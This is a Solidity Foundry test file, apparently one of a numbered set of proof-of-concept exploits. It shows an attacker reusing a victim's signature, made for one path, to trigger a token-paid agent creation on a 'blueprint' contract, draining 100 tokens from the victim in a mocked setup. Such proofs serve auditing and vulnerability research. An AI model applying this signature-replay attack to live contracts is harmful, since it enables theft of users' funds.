// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L04_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _configurePayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _fundAndApprove(victim);

        _victim(victim);
        _attacker(address(0xBEEF));
        _protocol(address(blueprint));

        bytes memory sig = _sign(pk);

        vm.prank(address(0xBEEF));
        blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        assertEq(
            mockToken.balanceOf(victim),
            1000e18 - COST,
            "victim did not pay via reused NFT-path signature"
        );
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
